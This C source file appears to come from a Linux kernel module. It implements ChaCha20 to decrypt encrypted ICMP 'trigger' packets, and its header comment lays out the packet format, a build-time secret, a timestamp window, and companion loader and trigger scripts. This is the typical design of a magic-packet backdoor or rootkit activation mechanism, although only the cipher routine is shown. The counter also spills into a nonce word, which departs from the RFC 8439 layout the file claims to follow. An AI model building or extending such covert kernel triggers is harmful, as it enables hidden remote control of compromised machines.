/* icmp_chacha.c — kernel-side ChaCha20 (RFC 8439) for trigger payload
 * decryption. Self-contained: no userspace headers, no allocation.
 * Mirrors loader/chacha20.c exactly (same QR rounds, same state layout)
 * so trigger.py (userspace encrypt) and icmp.c (kernel decrypt) agree.
 *
 * Trigger packet payload layout (32 bytes; scripts/trigger.py is the writer):
 *   [8-byte timeval][12-byte nonce][12-byte ciphertext of magic(8)||be32 ts]
 *   plus zero padding. The kernel decrypts at payload+20 with the nonce at
 *   payload+8 and checks the timestamp inside TRIGGER_TS_WINDOW.
 * Key: TRIGGER_SECRET (32 bytes, from config.mk, baked at build).
 */

#include <linux/types.h>

#define CHACHA_ROTL(x, n) (((x) << (n)) | ((x) >> (32 - (n))))
#define CHACHA_QR(a, b, c, d)          \
    do {                               \
        a += b; d ^= a; d = CHACHA_ROTL(d, 16); \
        c += d; b ^= c; b = CHACHA_ROTL(b, 12); \
        a += b; d ^= a; d = CHACHA_ROTL(d, 8);  \
        c += d; b ^= c; b = CHACHA_ROTL(b, 7);  \
    } while (0)

static void icmp_chacha_block(u32 out[16], const u32 in[16])
{
    u32 x[16];
    int i;

    for (i = 0; i < 16; i++)
        x[i] = in[i];
    for (i = 0; i < 10; i++) {
        CHACHA_QR(x[0], x[4], x[8],  x[12]);
        CHACHA_QR(x[1], x[5], x[9],  x[13]);
        CHACHA_QR(x[2], x[6], x[10], x[14]);
        CHACHA_QR(x[3], x[7], x[11], x[15]);
        CHACHA_QR(x[0], x[5], x[10], x[15]);
        CHACHA_QR(x[1], x[6], x[11], x[12]);
        CHACHA_QR(x[2], x[7], x[8],  x[13]);
        CHACHA_QR(x[3], x[4], x[9],  x[14]);
    }
    for (i = 0; i < 16; i++)
        out[i] = x[i] + in[i];
}

/* Decrypt in place. key: 32 bytes, nonce: 12 bytes. */
void icmp_chacha20_xor(u8 *buf, size_t len,
                              const u8 key[32], const u8 nonce[12])
{
    u32 state[16], block[16];
    u8 ks[64];
    size_t off = 0, n;
    int i;

    state[0] = 0x61707865; state[1] = 0x3320646e;
    state[2] = 0x79622d32; state[3] = 0x6b206574;
    for (i = 0; i < 8; i++)
        state[4 + i] = ((const u32 *)key)[i];
    state[12] = 0;
    for (i = 0; i < 3; i++)
        state[13 + i] = ((const u32 *)nonce)[i];

    while (off < len) {
        icmp_chacha_block(block, state);
        state[12]++;
        if (state[12] == 0)
            state[13]++;
        ((u32 *)ks)[0] = block[0]; ((u32 *)ks)[1] = block[1];
        ((u32 *)ks)[2] = block[2]; ((u32 *)ks)[3] = block[3];
        ((u32 *)ks)[4] = block[4]; ((u32 *)ks)[5] = block[5];
        ((u32 *)ks)[6] = block[6]; ((u32 *)ks)[7] = block[7];
        ((u32 *)ks)[8] = block[8]; ((u32 *)ks)[9] = block[9];
        ((u32 *)ks)[10] = block[10]; ((u32 *)ks)[11] = block[11];
        ((u32 *)ks)[12] = block[12]; ((u32 *)ks)[13] = block[13];
        ((u32 *)ks)[14] = block[14]; ((u32 *)ks)[15] = block[15];
        n = len - off > 64 ? 64 : len - off;
        for (i = 0; i < (int)n; i++)
            buf[off + i] ^= ks[i];
        off += n;
    }
}
